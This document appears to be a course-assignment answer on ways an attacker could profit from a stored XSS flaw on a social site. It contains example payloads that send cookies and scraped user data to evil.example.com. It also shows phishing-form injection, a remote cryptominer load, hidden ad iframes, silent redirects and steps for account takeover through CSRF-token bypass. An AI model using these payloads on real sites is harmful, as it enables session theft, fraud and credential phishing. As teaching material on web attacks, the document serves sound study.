# Question B: Monetizing the Vulnerability

## Overview

Eve can monetize the stored XSS vulnerability in multiple ways. The attack is particularly lucrative because the injected script runs in the **same origin** as friendly.com with the **visitor's session**, granting it the full power of the legitimate website's authentication and any monetization features the platform offers.

---

## 1. Session Hijacking and Account Takeover (Direct Monetary Gain)

### Mechanism

The script running on friendly.com has access to `document.cookie`, which contains the visitor's session cookie. Eve's script can exfiltrate it:

```html
<script>
  new Image().src = 'https://evil.example.com/steal?cookie=' + document.cookie;
</script>
```

Eve then replays the stolen cookie to impersonate the victim on friendly.com.

### Revenue

- **Premium account hijacking.** If the platform offers premium subscriptions with a monetary value (e.g., boosted profiles, analytics), Eve can downgrade the victim's plan and upgrade her own using the victim's payment method.
- **Direct fund theft.** If the platform supports payments between users (tipping, gifting, marketplace transactions), Eve can authorize transfers to her own account.
- **Account resale.** Social media accounts with many followers or long histories can be sold on underground markets.

---

## 2. CSRF-Amplified Financial Fraud (No External Server Needed)

### Mechanism

Because the injected script runs with the victim's identity on friendly.com's origin, it can issue **authenticated HTTP requests** to any endpoint on friendly.com — effectively amplifying Cross-Site Request Forgery. CSRF protections (tokens in hidden form fields) are bypassed because JavaScript can read the token from the DOM and include it in forged requests.

Eve's script could, for example, change the victim's email address to one she controls, enable two-factor authentication bound to her own phone number, then change the victim's password — gaining full permanent account control.

### Revenue

Complete account takeover for resale or for accessing any financial features the platform provides.

---

## 3. Ad Fraud and Revenue Sharing Scams

### Mechanism

Eve embeds invisible `<iframe>` elements that load advertising networks or embeds with affiliate links. Since the script runs on friendly.com, the ads are served within the victim's page view, counting as legitimate traffic:

```html
<iframe src="https://ads.evil.com/banner?aff_id=EVE123" style="display:none"></iframe>
```

She can also redirect visitors through affiliate or CPA (cost-per-action) networks:

```html
<script>
  // Redirect silently after a short delay — victim may never notice
  setTimeout(() => {
    window.location.href = 'https://malicious-site.example.com/?ref=EVE';
  }, 5000);
</script>
```

### Revenue

- Per-impression revenue from ad networks
- Per-click / per-signup commissions from affiliate programs
- "Ad injection" revenue from malicious adware networks

---

## 4. Malicious Redirects and Phishing for External Revenue

### Mechanism

Eve can redirect visitors to phishing pages hosted on her own servers (or rented hosting) that mimic friendly.com or other services:

```html
<script>
  document.body.innerHTML =
    '<h2>Your session has expired. Please log in again.</h2>' +
    '<form action="https://evil.example.com/phish">' +
    '<input name="username" placeholder="Username">' +
    '<input name="password" type="password" placeholder="Password">' +
    '<button>Log In</button></form>';
</script>
```

### Revenue

- Selling stolen credentials on dark web markets
- Using stolen credentials to access email, banking, or other accounts linked to the same user
- Further phishing campaigns using the stolen identity

---

## 5. Cryptomining (Cryptojacking)

### Mechanism

Eve can embed a JavaScript-based cryptocurrency miner (e.g., CoinHive-style script) into her profile:

```html
<script src="https://evil.example.com/miner.js"></script>
```

Every visitor's browser silently mines cryptocurrency on Eve's behalf, using their CPU cycles.

### Revenue

- Mined cryptocurrency transferred to Eve's wallet
- High volume is achievable since social network profiles attract organic, repeat traffic

---

## 6. Selling Aggregated Visitor Data

### Mechanism

By combining multiple data points extracted from each visitor's session — username, profile URL, email (if accessible in the DOM), friend list, and browsing behavior within the same session — Eve builds a rich profile database.

```html
<script>
  const data = {
    username: document.querySelector('.current-username').textContent,
    email: document.querySelector('.user-email')?.textContent,
    friends: document.querySelectorAll('.friend-link').length,
    cookie: document.cookie,
  };
  new Image().src = 'https://evil.example.com/sell?' +
    'u=' + encodeURIComponent(data.username) +
    '&e=' + encodeURIComponent(data.email || '') +
    '&f=' + data.friends +
    '&c=' + encodeURIComponent(data.cookie);
</script>
```

### Revenue

- Selling the aggregated data to data brokers, advertisers, or malicious actors
- Building targeted phishing databases with verified usernames and session cookies

---

## Most Lucrative Vectors — Summary

| Vector | Effort | Revenue Potential | Detection Risk |
|---|---|---|---|
| Session hijacking → account takeover | Low | High | Medium |
| CSRF-amplified financial fraud | Low | High | Medium |
| Ad fraud / affiliate | Low | Medium | Low |
| Phishing for credentials | Low | Medium | Low |
| Cryptomining | Low | Low-Medium | Low |
| Data brokerage | Low | Medium | Low |

The **most lucrative** approach depends on the platform's features, but **session hijacking combined with CSRF amplification** typically yields the highest returns because it gives Eve full control over the victim's account, including any monetary balances, payment methods, and connected services — all without needing to compromise any external infrastructure.
